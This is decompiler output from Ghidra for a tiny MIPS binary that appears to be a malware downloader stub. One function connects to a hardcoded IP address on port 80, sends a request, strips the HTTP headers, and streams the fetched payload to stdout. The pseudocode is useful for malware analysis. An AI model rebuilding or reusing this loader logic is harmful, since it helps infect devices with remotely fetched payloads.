/*
 * Decompilato con Ghidra 11.4.3
 * Programma: stub867d2a03.bin
 * Architettura: MIPS:LE:32:default
 * Filtro funzioni: .*
 */

// ---- FUN_004000a0 @ 004000a0 ----

uint FUN_004000a0(uint param_1,uint param_2,uint param_3,int param_4)

{
  return (param_3 & 0xff) << 0x10 | param_4 << 0x18 | ((param_2 & 0xff) << 0x10) >> 8 |
         param_1 & 0xff;
}


// ---- FUN_004000e8 @ 004000e8 ----

void FUN_004000e8(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 local_18;
  undefined4 local_14;
  undefined4 local_10;
  
  local_18 = param_1;
  local_14 = param_2;
  local_10 = param_3;
  (*(code *)PTR_FUN_00440510)(0x1006,3,&local_18);
  return;
}


// ---- FUN_00400134 @ 00400134 ----

void FUN_00400134(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  (*(code *)PTR_FUN_00440510)(0xfa4,param_1,param_2,param_3);
  return;
}


// ---- FUN_0040015c @ 0040015c ----

void FUN_0040015c(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  (*(code *)PTR_FUN_00440510)(0xfa3,param_1,param_2,param_3);
  return;
}


// ---- FUN_00400184 @ 00400184 ----

void FUN_00400184(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 local_18;
  undefined4 local_14;
  undefined4 local_10;
  
  local_18 = param_1;
  local_14 = param_2;
  local_10 = param_3;
  (*(code *)PTR_FUN_00440510)(0x1006,1,&local_18);
  return;
}


// ---- FUN_004001d0 @ 004001d0 ----

void FUN_004001d0(void)

{
  char cVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *puVar4;
  undefined4 uVar5;
  char *pcVar6;
  int iVar7;
  uint uVar8;
  char local_130 [4];
  undefined2 local_12c;
  undefined2 local_12a;
  undefined4 local_128;
  undefined1 auStack_11c [260];
  
  iVar7 = 0;
  pcVar6 = PTR_Elf32_Ehdr_004404c8 + 0x490;
  while (cVar1 = *pcVar6, pcVar6 = pcVar6 + 1, cVar1 != '\0') {
    iVar7 = iVar7 + 1;
  }
  local_12c = 2;
  local_12a = 0x5000;
  local_128 = (*(code *)PTR_FUN_00440508)(0x52,0x27,0x9b,0xa9);
  uVar5 = (*(code *)PTR_FUN_0044050c)(2,2,0);
  (*(code *)PTR_FUN_00440500)(uVar5,&local_12c,0x10);
  (*(code *)PTR_FUN_00440504)(uVar5,PTR_Elf32_Ehdr_004404c8 + 0x498,iVar7 + 0x12);
  puVar2 = PTR_FUN_004404f4;
  uVar8 = 0;
  do {
    iVar7 = (*(code *)puVar2)(uVar5,local_130,1);
    puVar4 = PTR_FUN_00440504;
    puVar3 = PTR_FUN_004404f4;
    if (iVar7 != 1) break;
    uVar8 = uVar8 << 8 | (int)local_130[0];
  } while (uVar8 != 0xd0a0d0a);
  while (iVar7 = (*(code *)puVar3)(uVar5,auStack_11c,0x100), 0 < iVar7) {
    (*(code *)puVar4)(1,auStack_11c,iVar7);
  }
  return;
}


// ---- entry @ 00400368 ----

void processEntry entry(void)

{
  (*(code *)PTR_FUN_004404f8)();
  return;
}


// ---- FUN_004003a0 @ 004003a0 ----

void FUN_004003a0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 int param_5)

{
  syscall(0);
  if (param_5 == 0) {
    return;
  }
                    /* WARNING: Could not recover jumptable at 0x00400404. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  (*(code *)PTR_LAB_004404fc)(param_1,param_3,param_4);
  return;
}


// ---- FUN_0040042c @ 0040042c ----

undefined4 FUN_0040042c(void)

{
  undefined4 in_v0;
  undefined4 *puVar1;
  int unaff_gp;
  
  puVar1 = (undefined4 *)(**(code **)(unaff_gp + -0x7fc0))();
  *puVar1 = in_v0;
  return 0xffffffff;
}


// ---- FUN_00400470 @ 00400470 ----

undefined * FUN_00400470(void)

{
  return PTR_DAT_004404ec;
}


